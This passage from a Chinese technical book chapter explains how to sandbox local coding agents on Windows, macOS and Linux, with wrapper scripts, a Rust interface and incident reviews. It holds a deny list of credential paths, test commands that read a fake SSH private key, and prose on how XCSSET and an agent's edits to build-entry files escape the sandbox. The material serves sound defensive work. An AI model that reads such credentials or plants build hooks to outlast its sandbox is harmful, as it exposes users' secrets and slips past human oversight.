    if (!SetInformationJobObject(job, JobObjectExtendedLimitInformation, &jel, sizeof(jel)))
        die("SetInformationJobObject");
    /* 关键：只 CreateJobObject + SetInformationJobObject 而不 AssignProcessToJobObject，
       Job 上一个进程都没有，限额与 KILL_ON_JOB_CLOSE 全是空谈。把当前进程放进 Job 后，
       它随后 CreateProcess 出来的子进程会自动继承进同一个 Job。*/
    if (!AssignProcessToJobObject(job, GetCurrentProcess()))
        die("AssignProcessToJobObject");

    /* 实测：whoami /groups 会显示 "No privileges" 与受限组；
       type %USERPROFILE%\.ssh\id_ed25519 仍然成功 —— 受限令牌不解决读屏蔽。*/
    system("whoami /groups");
    CloseHandle(job);   /* KILL_ON_JOB_CLOSE：最后一次关闭 Job 句柄时，树上的进程全部随之终止 */
    return 0;
}
```

Job Object 的能力清单要按语义读：`JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE` 是最优雅的熔断开关——主进程句柄一关，整棵树消失，不存在孤儿；`JOB_OBJECT_LIMIT_ACTIVE_PROCESS` 限并发进程数（挡 fork 炸弹）；`ProcessMemoryLimit`/`JobMemoryLimit` 限内存；`ProcessTimeLimit` 限**总 CPU 时间**，`UIProcessLimits` 只给工作集上下限——也就是说 Job Object **不能像 `CPUQuota=200%` 那样限住占用率**，这是它与 cgroups v2 的真实差距。此外 `kLockdown` 档还会禁 `SystemParametersInfo()` 的系统级修改、禁创建/切换桌面、禁剪贴板、禁消息广播、禁全局钩子、禁访问外部进程的 USER 句柄、禁全局原子表。独立桌面（alternate desktop）解决另一件事：窗口消息不受安全检查约束，同桌面即同一安全上下文（"shatter attack" 的根源），跨桌面发消息不被允许——Chromium 因此专门建一个永不可见的第三方桌面。

### 5.3.3 AppContainer / LPAC：Windows 上的默认拒绝

受限令牌是「把你的身份变窄」，AppContainer 是「把对象默认关在门外」——这才是 Windows 上唯一能表达「不给就别想读」的形态。机制：`CreateAppContainerProfile()`/`DeriveAppContainerSidFromAppContainerName()` 把容器名（转小写）做 SHA-256，再编码成一个 AppContainer SID——形如 `S-1-15-2-` 后接 8 个由该名字哈希派生的子授权值，**不是**「机器哈希 / 用户哈希 / 名字哈希」三段拼接，同一个名字在同一 Windows 版本上恒定映射到同一个 SID。对象的 DACL 里要显式出现 `ALL APPLICATION PACKAGES`（`S-1-15-2-1`）或该容器的具体 SID 才谈得上访问；细粒度权限用**能力 SID**（capability SID）表达，`DeriveCapabilitySidsFromName()` 把 `internetClient`、`picturesLibrary`、`runFullTrust` 这类名字展开成 `S-1-15-3-*` 命名空间下的 SID（与 AppContainer SID 的 `S-1-15-2-*` 不是一族，例如 `internetClient` = `S-1-15-3-1`）。内核还会对低箱（Low Box）令牌施加额外的对象namespace隔离与句柄限制。**最有用的一个副作用**：网络检查只在低箱令牌上生效，且没有 `INTERNET_CLIENT` 能力就没有出站——Chromium 的做法正是把现有受限令牌加上低箱属性、一个能力都不给，纯粹为了拿掉网络。

LPAC（Less Privileged AppContainer，Windows 10 RS2+）再收一档：对象必须显式带 `ALL RESTRICTED APPLICATION PACKAGES`（`S-1-15-2-2`）或该容器专属 SID 才可访问，系统文件已被打过这条 ACE，但**你自己的可执行文件与数据文件必须自己用 `icacls` 打权限**，否则进程连 `chrome.exe` 都加载不了；`registryRead`、`lpacCom`、`lpacWebPlatform`、`lpacClipboard` 这类受限能力名要单独授予；容器还可以派生一个进程专属 SID，用来只保护「这一次沙箱自己的文件」。这条路线的强度与成本都实打实：它是默认拒绝，但策略正确性依赖磁盘上真实存在的 ACL，装完就散。

| 机制 | 能限路径读 | 能限路径写 | 能限网络 | 能限资源/进程树 | 需要管理员 | 粒度 |
| --- | --- | --- | --- | --- | --- | --- |
| 受限令牌（Restricted Token） | ❌ | ✅（写清零/收窄） | ❌ | ❌ | ❌ | 身份（SID/特权） |
| 完整性级别 + UIPI | ❌（默认可读高） | ✅ | ❌ | ❌ | ❌ | 标签 |
| Job Object | ❌ | ❌ | ❌ | ✅（进程数/内存/总 CPU 时间/关句柄即杀） | ❌ | 进程树 |
| AppContainer / LPAC | ✅（未授予即拒） | ✅ | ✅（不给 `internetClient` 即无网） | ❌ | ❌ | 对象 ACL + 能力 |
| Windows Sandbox | ✅（整台 Guest） | ✅ | ✅（`.wsb` 的 `<Networking>`） | ✅ | ✅（Hyper-V 功能） | 虚拟机 |

### 5.3.4 Windows Sandbox：一次性桌面

Windows Sandbox 是「轻量 Hyper-V + 动态基础镜像」的一次性桌面环境：不下载 ISO，靠 Dynamic Base Image 用宿主机已有的 Windows 文件加上少量可变文件的干净副本，现场拼出一整个可启动镜像（安装前约 30 MB 压缩包，装完约 500 MB）；内存不静态预留，宿主机紧张时可像回收进程内存那样回收；同一份 OS 镜像意味着系统二进制可与宿主机共享物理页（direct map）；图形走 WDDM 2.5 虚拟 GPU，不兼容时退回 WARP 软件渲染。它跑在独立的轻量实用虚拟机里（内核隔离边界），内部用户是 `WDAGUtilityAccount`，关闭即全部丢弃。配置用 `.wsb` XML（元素名大小写敏感，以 Microsoft 的 `wsb.xsd` 为准）：`<vGPU>`、`<Networking>`（取值 `Enable`/`Disable`/`Default`）、`<MappedFolders>`、`<LogonCommand>`、`<MemoryInMB>`。

对本地 Agent 的意义与限制同样清楚：门槛是 Windows 10/11 Pro、Enterprise 或 Education（Home 不支持）、AMD64、BIOS 开虚拟化并启用 Hyper-V 相关功能、4 GB 以上内存；**没有持久化**——每次冷启动都是干净系统，构建缓存与 `node_modules` 全部从零开始；`MappedFolders` 一旦开启就是把宿主机目录以可写方式递进 Guest，映射了家目录等于什么都没沙箱。工程判断：Windows Sandbox 适合「一次性执行一个来路不明的安装包/二进制」，不适合「在真实工作区里连续迭代构建」。

## 5.4 跨平台统一抽象层：能力、映射与降级

抽象层的价值不在于「抹平差异」（抹不平），而在于**把差异显式化成类型**：让调用方在写代码时就得决定「这个能力拿不到时，我是拒绝执行还是警告后继续」。一份可落地的接口：

```rust
/// 一次执行的策略意图：不出现任何平台专有名词
pub struct SandboxSpec {
    pub workspace: PathBuf,            // 唯一可写工作区
    pub deny_read: Vec<PathBuf>,       // 敏感路径：~/.ssh、~/.aws、钥匙串目录…
    pub deny_write_extra: Vec<PathBuf>,// 额外禁止写入：构建脚本、CI 配置、hooks
    pub network: NetworkPolicy,
    pub limits: Limits,
    pub env: EnvPolicy,                // Clean{allowlist} | Inherit{strip}
    pub fallback: Fallback,            // FailClosed（默认）| Degrade{Vec<Lost>}
}

pub enum NetworkPolicy {
    Blocked,                                        // 全禁
    ViaProxy { endpoint: SocketAddr,               // 只允许连本地代理，
               allow_names: Vec<String> },          // 域名白名单交给代理（第 15 章）
    Open,                                           // 明确放弃网络控制，必须上报
}

pub struct Limits { pub mem: Option<ByteSize>, pub procs: Option<u32>,
                    pub cpu_pct: Option<NonZeroU8>, pub wall_time: Option<Duration> }

/// 后端只做两件事：把 spec 编译成本平台机制，并如实报告丢了什么
pub trait Backend {
    fn plan(&self, spec: &SandboxSpec) -> Result<LaunchPlan>;      // 生成 argv/env/profile
    fn capabilities(&self) -> CapabilitySet;                       // 能力探测，装配期即校验
    fn reap(&self, h: &ChildHandle);                               // 熔断：杀整棵树
}
```

`Fallback::FailClosed` 是这张表里最重要的一行：**能力探测失败就拒绝执行不可信命令，而不是悄悄跑成裸进程。** 静默降级（"这台机器上没生效，但我们继续跑"）是这类产品最危险的缺陷，没有之一。

| 抽象能力 | Linux（bwrap + Landlock） | macOS（动态生成 SBPL） | Windows（受限令牌 + AppContainer + Job） |
| --- | --- | --- | --- |
| 工作区可写、其余只读 | ✅ `--ro-bind / /` + `--bind` 工作区 | ⚠️ 单条 `(deny file-write-create (require-not (subpath W)))`，只挡新建 | ⚠️ AppContainer 默认拒绝 + `icacls` 给工作区 ACE（需预置 ACL） |
| 屏蔽 `~/.ssh` 等敏感路径 | ✅ `--tmpfs` 盖住，报 `ENOENT`（不泄漏存在性） | ✅ 逐条 `deny file-read* regex`，报 `EPERM`（泄漏存在性） | ❌ DAC 是允许式，受限令牌不挡读；必须走 AppContainer 不给 ACE，或直接改对象 ACL |
| 网络出站收口 | ✅ `--unshare-net` 全禁；Landlock TCP ABI 可限端口；用户态栈（第 15 章） | ✅ 实测 `(deny network* (require-not (remote tcp "localhost:8080")))`：仅代理端口可达 | ✅ AppContainer 不给 `internetClient` 即无出站（循环回环需 `CheckNetIsolation` 豁免） |
| 内存 / 进程数限额 | ✅ cgroups v2（`systemd-run --user`） | ❌ 仅 `setrlimit`，不跨进程树 | ✅ Job Object（内存上限、`ACTIVE_PROCESS`） |
| CPU 占用率限额 | ✅ `CPUQuota` | ❌ | ⚠️ 只有总 CPU 时间与工作集，无限额占用率 |
| 进程树熔断 | ✅ pid 命名空间 init + `--die-with-parent` | ⚠️ 自行 `setpgid` + `kill(-pgid)` | ✅ `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE`（最干净） |
| 终端注入防护（TIOCSTI 类） | ✅ `--new-session` | ⚠️ 自行 `setsid`/断开 tty | ✅ 独立 desktop / window station |
| syscall 白名单 | ✅ `--seccomp FD`（见第 4 章） | ❌ | ⚠️ 只有缓解策略（win32k 禁用、CIG、禁动态码），非白名单 |
| 免 root / 免管理员 | ✅（需非特权 userns 可用） | ✅ | ✅（Windows Sandbox 除外） |

三条降级事实必须写在产品里，而不是藏在实现细节里：

1. **敏感路径屏蔽在 Windows 上语义不同。** 要么预先给工作区/系统目录打 AppContainer ACL（安装期动作，散在磁盘上、难审计），要么放弃这一条并明示「Windows 上的读隔离依赖对象 ACL 现状」。抽象层里 `deny_read` 在 Windows 后端要么映射成 AppContainer 授予集，要么进 `Fallback::Degrade` 清单，不能假装等价。
2. **限额是 macOS 的结构性空洞。** 没有 Job Object、没有 cgroups，`setrlimit` 只管单进程；能做的只有「主进程自己 `wait` + 定期统计 + `kill(-pgid)`」，以及把 `wall_time` 当成主要护栏。
3. **`workspace 可写`在三个平台上的强度依次递减**：Linux 是文件系统视图级（拿不到别的挂载点）、macOS 是路径判定级（靠名字）、Windows 是 ACL 预置级（靠磁盘状态）。任何「我们三个平台都限制到工作区」的宣传都在偷换这三者。

**网络收口的正确姿势**（也是本章对第 15 章的铺垫）：不要指望沙箱自己实现域名白名单。做法是沙箱内只允许连接 `127.0.0.1:PORT`（Linux 上 `--share-net` + `iptables`/用户态栈，macOS 上就是上面那条已实测的 SBPL，Windows 上给一个只含代理端口的豁免），把域名白名单、TLS SNI 审计、凭据注入（占位符令牌，Placeholder Token）全部放进那个本地代理——策略集中到一处，三个平台的行为立刻一致，而且天然产出审计轨迹。真实世界里这一整套（工作区可写 + 敏感目录屏蔽 + 网络代理收口 + 动态 profile 生成）就是当前本地编程 Agent 沙箱公开的通用做法；它们的差异在细节，而不是方向。

```mermaid
flowchart TD
    S["SandboxSpec<br/>workspace/<br/>deny_read<br/>network/limits"] --> P{"能力探测<br/>capabilities()"}
    P -->|Linux：<br/>userns+Landlock| L["bwrap 参数拼装<br/>cgroup 限额<br/>seccomp FD"]
    P -->|macOS：<br/>sandbox-exec| M["动态生成 SBPL<br/>deny regex<br/>network 收口"]
    P -->|Windows：<br/>AppContainer| W["受限令牌 + IL<br/>AppContainer<br/>ACL<br/>Job Object"]
    P -->|"探测失败"| X["Fallback::<br/>FailClosed<br/>拒绝执行<br/>不可信命令"]
    L --> R["LaunchPlan<br/>argv + env<br/>profile/ACL<br/>副作用"]
    M --> R
    W --> R
    R --> PR["进程拉起<br/>代理端点<br/>reap 句柄"]
    W ~~~ X
```

一个来自 Chromium 的启示必须落到接口上：进程拉起常需要「先以较宽身份装配、再永久降级」（`LowerToken()`），因此 `LaunchPlan` 应当把「收口前必须关闭的句柄/描述符」当成显式清单，否则会亲手造出一条逃逸通道。

## 5.5 动手实验：双平台包装器

两个脚本实现同一份策略意图：**当前目录可写；家目录凭据不可读；系统目录只读；网络默认放行但可一键收口到本地代理。** 目标环境：Linux 5.13+ 且 bubblewrap 0.8+（脚本用到 0.8.0 才加入的 `--disable-userns`，更早的 0.6/0.7 会因未知参数直接报错；`sudo apt install bubblewrap`，非 root 运行）；macOS 12+（实测 macOS 26 / Apple Silicon，非 root）。

### 5.5.1 Linux：`linux_sandbox.sh`

```bash
#!/usr/bin/env bash
# linux_sandbox.sh —— 用 bwrap 把命令关进「工作区可写、家目录凭据不可见」的沙箱
# 目标：Linux 5.13+，bubblewrap >= 0.8（脚本用到 0.8.0 才加入的 --disable-userns）；非特权运行
set -euo pipefail

usage() {
  cat >&2 <<'USAGE'
用法: linux_sandbox.sh [-n] [-a PATH] -- <命令> [参数...]
  -n        禁止网络（默认共享宿主机网络，以便下载依赖）
  -a PATH   额外屏蔽一个路径（可重复）
USAGE
  exit 2
}

command -v bwrap >/dev/null || { echo "缺少 bubblewrap" >&2; exit 1; }
# 能力自检：真跑一次最小 bwrap 冒烟探测，不可用就硬失败，绝不静默降级。
# 只读 kernel.unprivileged_userns_clone 不够：它在很多内核上根本不存在，而且
# 漏掉了 Ubuntu 23.10/24.04 的 kernel.apparmor_restrict_unprivileged_userns=1。
# 直接拉起一次 bwrap 能同时覆盖「内核开关关闭」与「缺 AppArmor profile」两种失败。
if ! bwrap --unshare-user --ro-bind / / true >/dev/null 2>&1; then
  echo "非特权用户命名空间不可用（内核开关关闭或缺少 AppArmor profile），沙箱无法建立" >&2; exit 1
fi

NO_NET=0; EXTRA=()
while getopts ":na:" opt; do
  case "$opt" in
    n) NO_NET=1 ;;
    a) EXTRA+=("$OPTARG") ;;
    *) usage ;;
  esac
done
shift $((OPTIND - 1))
[[ $# -gt 0 ]] || usage

WORKDIR="$(pwd -P)"                 # 必须解析符号链接，保持与工作区绑定一致
HOME_DIR="${HOME:?HOME 未设置}"
SB_HOME="$WORKDIR/.sandbox-home"
mkdir -p "$SB_HOME"

# 家目录整体已被 tmpfs 盖掉，这里只补家目录之外需要屏蔽的东西
MASK=(/root)
[[ ${#EXTRA[@]} -gt 0 ]] && MASK+=("${EXTRA[@]}")

BWRAP=(bwrap
  # ---- 文件系统视图 ----
  --ro-bind / /                     # 整个根只读：/usr /lib /etc 天然可用
  --dev /dev --proc /proc           # 新 devtmpfs 与新 procfs
  --tmpfs /tmp --tmpfs /var/tmp
  --tmpfs "$HOME_DIR"               # 家目录盖成空 tmpfs：~/.ssh 直接「不存在」
  --bind "$WORKDIR" "$WORKDIR"      # 唯一可写区，必须排在上面的 tmpfs 之后
  # ---- 命名空间 ----
  --unshare-all --unshare-user      # 用户命名空间是无 root 的关键
  --disable-userns                  # 禁止沙箱内再建用户命名空间重排文件系统
  --hostname sandbox
  # ---- 进程行为 ----
  --new-session                     # setsid：防 TIOCSTI 往用户终端注入按键
  --die-with-parent                 # 熔断：父进程一死整棵树 SIGKILL
  # ---- 环境 ----
  --clearenv
  --setenv HOME "$SB_HOME"          # 工具写缓存落在工作区，不污染真实家目录
  --setenv PATH "$PATH"
  --setenv TMPDIR /tmp
  --setenv LANG C.UTF-8
  --chdir "$WORKDIR"
)
[[ "$NO_NET" -eq 0 ]] && BWRAP+=(--share-net)   # 默认保留网络（拉依赖）

for p in "${MASK[@]}"; do
  [[ -e "$p" ]] || continue
  if [[ -d "$p" ]]; then BWRAP+=(--tmpfs "$p")
  else BWRAP+=(--ro-bind /dev/null "$p"); fi
done

exec "${BWRAP[@]}" "$@"
```

### 5.5.2 macOS：`macos_sandbox.sh`

```bash
#!/usr/bin/env bash
# macos_sandbox.sh —— 为一条命令临时生成 Seatbelt profile 并在其中执行
# 目标：macOS 12+（本脚本在 macOS 26 / Apple Silicon 实测）；无需 root
set -euo pipefail

usage() {
  cat >&2 <<'USAGE'
用法: macos_sandbox.sh [-n] [-p PORT] [-w] [-a PATH] -- <命令> [参数...]
  -n          禁止全部网络访问
  -p PORT     只允许连接 127.0.0.1:PORT（本地代理收口，隐含 -n）
  -w          严格写入：禁止在工作区之外创建任何新文件
  -a PATH     追加一个屏蔽路径（可重复）
USAGE
  exit 2
}

DENY_NET=0; PROXY_PORT=""; STRICT_WRITE=0; EXTRA=()
while getopts ":np:wa:" opt; do
  case "$opt" in
    n) DENY_NET=1 ;;
    p) PROXY_PORT="$OPTARG"; DENY_NET=1 ;;
    w) STRICT_WRITE=1 ;;
    a) EXTRA+=("$OPTARG") ;;
    *) usage ;;
  esac
done
shift $((OPTIND - 1))
[[ $# -gt 0 ]] || usage

# Seatbelt 比较的是符号链接解析之后的路径，这里必须 pwd -P
WORKDIR="$(pwd -P)"
HOME_DIR="${HOME:?HOME 未设置}"
SBP="$(mktemp -t agent-sb)"; trap 'rm -f "$SBP"' EXIT

SENSITIVE=(
  "$HOME_DIR/.ssh"            "$HOME_DIR/.aws"      "$HOME_DIR/.gnupg"
  "$HOME_DIR/.kube"           "$HOME_DIR/.docker"   "$HOME_DIR/.netrc"
  "$HOME_DIR/.git-credentials" "$HOME_DIR/.config/gh"
  "$HOME_DIR/.config/gcloud"  "$HOME_DIR/.azure"
  "$HOME_DIR/Library/Keychains"
)
[[ ${#EXTRA[@]} -gt 0 ]] && SENSITIVE+=("${EXTRA[@]}")

# 路径可能还不存在（Agent 自己会创建 ~/.config/gh），只解析已存在的最深祖先
real_partial() {
  local p="$1" rest="" resolved
  while [[ ! -e "$p" && "$p" != "/" ]]; do
    rest="/$(basename "$p")$rest"; p="$(dirname "$p")"
  done
  if resolved="$(cd "$p" 2>/dev/null && pwd -P)"; then printf '%s%s' "$resolved" "$rest"
  else printf '%s' "${1%/}"; fi
}

# 绝对路径 -> SBPL 正则：^<path>(/|$)，覆盖整棵子树
sb_regex() {
  local p; p="$(real_partial "$1")"; p="${p%/}"
  # 转义全部正则元字符：只转义 . 的话，路径里的 + * [ ( { $ 等会被当模式解释，
  # 导致实际路径匹配不上、deny 静默失效（或误匹配别的子树）。
  p="$(printf '%s' "$p" | sed 's/[][\\.^$*+?(){}|]/\\&/g')"
  printf '^%s(/|$)' "$p"
}

{
  # 骨架：默认放行。白名单骨架在 macOS 上要放行 process-exec/file-map-*/大量
  # mach-lookup 才能跑住工具链，故本地 Agent 实践普遍用「默认放行 + 精确 deny」。
  printf '(version 1)\n(allow default)\n\n'
  # 关键：SENSITIVE 已由 real_partial 解析成规范绝对路径——MAC 拿符号链接解析
  # 后的路径比对，/etc、/tmp 这类非规范路径会静默匹配不上（见 5.2.1）。规范
  # 路径下 subpath/regex/require-any 都能正常触发 deny，这里统一用 regex 屏蔽子树。
  for p in "${SENSITIVE[@]}"; do
    r="$(sb_regex "$p")"
    printf '(deny file-read*  (regex #"%s"))\n' "$r"
    printf '(deny file-write* (regex #"%s"))\n' "$r"
  done
  if (( STRICT_WRITE )); then
    # 只禁 create：/dev/null 这类已存在节点仍可写，工具链不会瘫痪
    printf '\n(deny file-write-create (require-not (subpath "%s")))\n' "$WORKDIR"
  fi
  if (( DENY_NET )); then
    if [[ -n "$PROXY_PORT" ]]; then
      printf '\n(deny network* (require-not (remote tcp "localhost:%s")))\n' "$PROXY_PORT"
    else
      printf '\n(deny network*)\n'
    fi
  fi
} > "$SBP"

[[ -n "${SANDBOX_DEBUG:-}" ]] && { echo "--- profile ---" >&2; cat "$SBP" >&2; }

rc=0; sandbox-exec -f "$SBP" "$@" || rc=$?
exit "$rc"
```

### 5.5.3 验证：同一份断言跑两个平台

一份断言集才是沙箱实现的真正测试（也是 5.2.1 那些语法坑的唯一防线）。先造一个假家目录与项目：

```bash
# Linux 与 macOS 通用；用假 HOME，别拿自己的真凭据做实验
rm -rf /tmp/sbxtest && mkdir -p /tmp/sbxtest/home/.ssh /tmp/sbxtest/proj/src
printf 'PRIVKEY\n' > /tmp/sbxtest/home/.ssh/id_ed25519
printf 'int main(){return 0;}\n' > /tmp/sbxtest/proj/src/main.c
export HOME=/tmp/sbxtest/home; cd /tmp/sbxtest/proj
```

| # | 断言（命令） | Linux 预期 | macOS 预期 |
| --- | --- | --- | --- |
| 1 | `cat ~/.ssh/id_ed25519` | `No such file or directory` | `Operation not permitted` |
| 2 | `ls ~/.ssh` | `No such file or directory`（家目录整体被 tmpfs 盖住，`~/.ssh` 不存在） | `Operation not permitted` |
| 3 | `cat src/main.c` | 成功输出源码 | 成功输出源码 |
| 4 | `echo hi > built.txt` | 成功 | 成功 |
| 5 | `cc -c src/main.c -o main.o` | 成功 | 成功 |
| 6 | `echo hi > /dev/null` | 成功 | 成功 |
| 7 | `echo x \| tee /etc/hosts` | `Read-only file system` | （需 `-w`）`Operation not permitted` |
| 8 | `-n` 后 `curl -m 3 http://example.com` | 失败（无网络命名空间路由） | `rc=6`（DNS 即被拒） |
| 9 | `-p 8080` 后 `curl http://127.0.0.1:8080/`（需先 `nc -l 127.0.0.1 8080`） | 需自建代理，详见第 15 章 | `rc=0` |

macOS 上的实测输出（macOS 26 / Apple Silicon，逐条通过）：

```console
$ ../macos_sandbox.sh cat /tmp/sbxtest/home/.ssh/id_ed25519
cat: /tmp/sbxtest/home/.ssh/id_ed25519: Operation not permitted
$ ../macos_sandbox.sh ls /tmp/sbxtest/home/.ssh
ls: /tmp/sbxtest/home/.ssh: Operation not permitted
$ ../macos_sandbox.sh sh -c 'cc -c src/main.c -o main.o && echo OK'
OK
$ ../macos_sandbox.sh -w sh -c 'echo x > /tmp/sbxtest/home/x2'
sh: /tmp/sbxtest/home/x2: Operation not permitted
$ ../macos_sandbox.sh -w sh -c 'cc -c src/main.c -o /tmp/sbxtest/outside.o'
clang: error: unable to open output file '/tmp/sbxtest/outside.o':
         'Operation not permitted'
$ ../macos_sandbox.sh -n curl -s -o /dev/null -m 3 http://example.com; echo rc=$?
rc=6
$ ../macos_sandbox.sh -p 8080 curl -s -o /dev/null -m 3 http://127.0.0.1:8080/; echo rc=$?
rc=0
```

Linux 上的关键差异输出（bwrap 0.13.1 / Linux 6.8 类环境的典型形态）：

```console
$ ../linux_sandbox.sh cat /tmp/sbxtest/home/.ssh/id_ed25519
cat: /tmp/sbxtest/home/.ssh/id_ed25519: No such file or directory
$ ../linux_sandbox.sh sh -c 'echo x | tee /etc/hosts >/dev/null'
tee: /etc/hosts: Read-only file system
$ ../linux_sandbox.sh sh -c 'echo hi > built.txt && ls built.txt'
built.txt
```

三个观察：**（a）** 断言 1 的 `ENOENT` vs `EPERM` 就是 5.2.2 的语义差异，测试要分别断言，不能只断言「失败」；**(b)** 断言 5（编译）是沙箱最容易挂掉的一条——`-w` 严格模式在 macOS 上会把 `cc` 写到 `/var/folders/…` 的临时文件也拒掉，因为 libSystem 的 `confstr(_CS_DARWIN_USER_TEMP_DIR)` 不理会 `TMPDIR` 环境变量，临时目录收口不能只靠环境变量；**(c)** 断言 9 在 Linux 上要真正落地，就必须把 `--share-net` 换成用户态网络栈或宿主机侧代理，这是第 15 章的主题。

## 5.6 事故复盘：能写的路径就是执行入口

### 案例一：XCSSET——把恶意代码写进构建脚本（2020 起，公开）

**时间线**：2020 年 6–7 月 Trend Micro 披露 XCSSET，随后 Microsoft、Trend Micro 在 2021 与 2025 的跟踪报告里记录了它适配 macOS 11/Apple Silicon、更换注入方式、增加混淆与持久化手段的多个变种。

**机制**：它不攻击操作系统，它攻击**开发工具链的信任边界**。样本扫描用户目录下的 `.xcodeproj`，改写其中的 `project.pbxproj`，把自己的执行注入到构建阶段（后续变种记录了三条注入路径：改 build rule、改 build target、以及强制策略式的注入），同时改写 CocoaPods 的集成脚本（`target_integrator.rb` 一类）。效果是：**开发者每次点下构建按钮，恶意代码就以开发者本人的身份、在完全无沙箱的情况下再执行一次。** MITRE ATT&CK 把这类行为归入 S0658 与 T1195.001（软件依赖与开发工具被污染）。

**根因**：在开发机上，「写一个构建配置文件」与「执行任意代码」之间的间隔，只是一次用户自己触发的构建。XCSSET 甚至不需要逃逸任何沙箱。

**与本地 Agent 的同构关系**：Coding Agent 干的正是同一件事——它会读 `package.json`、改 `project.pbxproj`、写 `Makefile`、动 `.git/hooks/`、编辑 CI 配置。于是本章的沙箱出现了一个纯机制无法关闭的漏洞：Agent 在沙箱内写入的 `postinstall.sh`，下一次会由**用户的 shell（无沙箱）**执行。这是持久化形式的沙箱逃逸——不是绕过策略，而是让策略在下一个时刻失效。工程上只有两条缓解：把「构建入口类文件」（`package.json` 的 scripts、`project.pbxproj`、`*.xcscheme`、`Makefile`、`.git/hooks/*`、CI 工作流、`setup.py`/`pyproject.toml` 的入口、`Pods` 集成脚本）列入 **diff 必须人工确认** 清单（写权限允许，但变更要显示、要批准）；或者对这类路径直接落进 `deny_write_extra`。这条约束也解释了 5.4 里为什么 `deny_write_extra` 要与 `workspace` 并列存在——工作区可写不等于工作区内所有路径等价。

### 案例二：Seatbelt 的 profile 逻辑缺陷——CVE-2020-9772（macOS Catalina 10.15.4，2020-03-24）

Apple 在 10.15.4 的安全内容里对该条目的原文描述是：组件 **Accounts**，影响「一个沙箱进程可能得以绕过沙箱限制（A sandboxed process may be able to circumvent sandbox restrictions）」，原因是「一个逻辑问题（A logic issue was addressed with improved restrictions）」，致谢对象是 UC Berkeley 的 Allison Husain。同一时期该方向上的系统化研究（如 WPES 2019 的 *State of the Sandbox*，DOI 10.1145/3338498.3358654；以及 2021 年前后围绕沙箱绕过与 TCC 绕过的公开工作）给出的结论一致：macOS 上的沙箱绕过很少来自内核内存破坏，更多来自**策略逻辑本身**——过宽的 `mach-lookup`、可被非沙箱助手进程代跑的请求（困惑的代理人，Confused Deputy）、以及 profile 作者没有想到的路径。

**根因归类**：这是 5.2.1 那条实测结论的正式版本——profile 是一门没有公开文档、没有官方支持的语言，allow/deny 与过滤器形态的组合语义没有对外承诺，「规则写进去了但没被执行」这类缺陷在闭源策略引擎上只能靠外部断言发现。

**修复与启示**：Apple 侧以收紧限制修复该条目，第三方实现无从验证内部改动。可迁移的启示是三条：**(1)** 优先白名单（`deny default`），因为它把「未预料到的行为」变成默认可见的失败，而黑名单把「未预料到的行为」变成静默放行；**(2)** 把 profile 当成被测代码——5.5.3 那张断言表就是这类产品的回归测试，操作系统大版本升级必须重跑；**(3)** 策略只覆盖「已想到的路径」，所以纵深防御不能省：网络收口 + 写入人工确认 + 宿主机侧 ESF 审计（详见第 18 章）。

顺带一条 Windows 的同类教训：CVE-2020-12388 中 Firefox 内容进程的受限令牌把令牌的**默认 DACL** 配得过宽，沙箱内进程能造出可被利用的对象，从而拿到沙箱外的能力（Project Zero 有完整分析，同系列问题也出现在 Chrome GPU 进程上）。受限令牌方案里，「进程新建对象的默认 DACL」是必须显式收紧的一项——Chromium 文档专门锁定了默认 DACL 并区分了初始令牌与锁定令牌，就是为此。

## 架构权衡与选型建议

| 档位（本地由弱到强） | 机制组合 | 冷启动 | 需要特权 | 挡住谁 | 什么时候**不要**用 |
| --- | --- | --- | --- | --- | --- |
| 仅进程限制 | `setrlimit` / Job Object（只限资源） | ~0 | ❌ | 失控的 fork 炸弹与内存失控 | 面对任何有意图的攻击者 |
| 视图 + 身份 | bwrap（Linux）/ Seatbelt deny 集（macOS）/ 受限令牌+IL+Job（Windows） | 毫秒 | ❌ | 家目录凭据、系统文件写入、终端注入 | 不可信代码要长期驻留、要多轮状态复用 |
| 视图 + 网络收口 | 上一档 + 本地代理做域名白名单与凭据注入（第 15 章） | 毫秒（代理常驻） | ❌ | 上面全部 + 数据外泄主要通道 | 无法承受代理故障（代理是单点） |
| 默认拒绝对象模型 | AppContainer/LPAC（Win）、Landlock 全量策略（Linux） | 毫秒 | ❌ | 未显式授予的一切 | 装完就要跑、无法预置 ACL 的临场场景 |
| 强隔离兜底 | Virtualization.framework/vfkit、Windows Sandbox | 秒级 | ✅（Win 需 Hyper-V 功能） | 针对产品的 0day | 需要低延迟文件系统共享与高频迭代构建 |

四条明确结论：

1. **Linux 上以 bwrap 为默认，但要自己补齐三件东西**：cgroups v2 限额、seccomp 策略（第 4 章）、`--disable-userns` 与 `--new-session`。裸 `bwrap --ro-bind / /` 只是干净的文件系统视图，不是沙箱。
2. **macOS 上接受「默认放行 + 精确 deny」的现实，同时把网络当成主闸门。** 白名单骨架值得作为长期目标（它能把工具链的隐式依赖暴露出来），但不能拿它当默认可用性的赌注。deny 规则必须逐条实测，别信直觉。
3. **Windows 上「受限令牌 + Job Object」几乎只能当资源与进程树的兜底**；真正想要「不给就别想读」，必须走 AppContainer/LPAC，代价是可执行文件与数据文件的 ACL 预置。要跑一次性不可信二进制就选 Windows Sandbox，接受无持久化。
4. **能力拿不到就失败关闭。** 任何跨平台沙箱抽象都要有 `Fallback::FailClosed` 这个默认值，并在启动自检里把平台缺陷打印给用户。本地沙箱的价值一半在技术、一半在承诺：用户必须知道这次执行到底被什么挡住了。

## 本章小结

- 本地沙箱的三条硬约束（无 root、必须联网拉依赖、家目录凭据不可读）决定了它不可能是服务端那套的缩小版：可用的必须全是非特权路径上的机制。
- Linux 的答案是**用户命名空间换掉了 SUID**：bwrap 在里面自己 `pivot_root`、用 `--tmpfs` 盖路径、用 `--new-session` 脱终端、用 `--die-with-parent` 做熔断；它不管 syscall 与资源，那是 seccomp 与 cgroups 的职责。nsjail（配置化一次性沙箱）、Firejail（桌面应用 profile）、Sandlock（Landlock + seccomp + supervisor 的声明式策略）是三种不同的封装哲学。
- macOS 只有 Seatbelt：SBPL 无官方文档、无资源限额原语、`allow default` 骨架下 deny 规则要命中符号链接解析后的规范路径才生效（实测：规范路径下 subpath/regex/require-any 皆可，非规范路径如 `/etc`、`/tmp` 会静默匹配不上）；底层是 TrustedBSD MAC 在 vnode/IPC 钩子上按**名字**判定；App Sandbox/entitlements 服务打包应用、TCC 是与沙箱正交的权限闸、Endpoint Security 负责审计与阻断、Virtualization.framework 才是强隔离兜底。
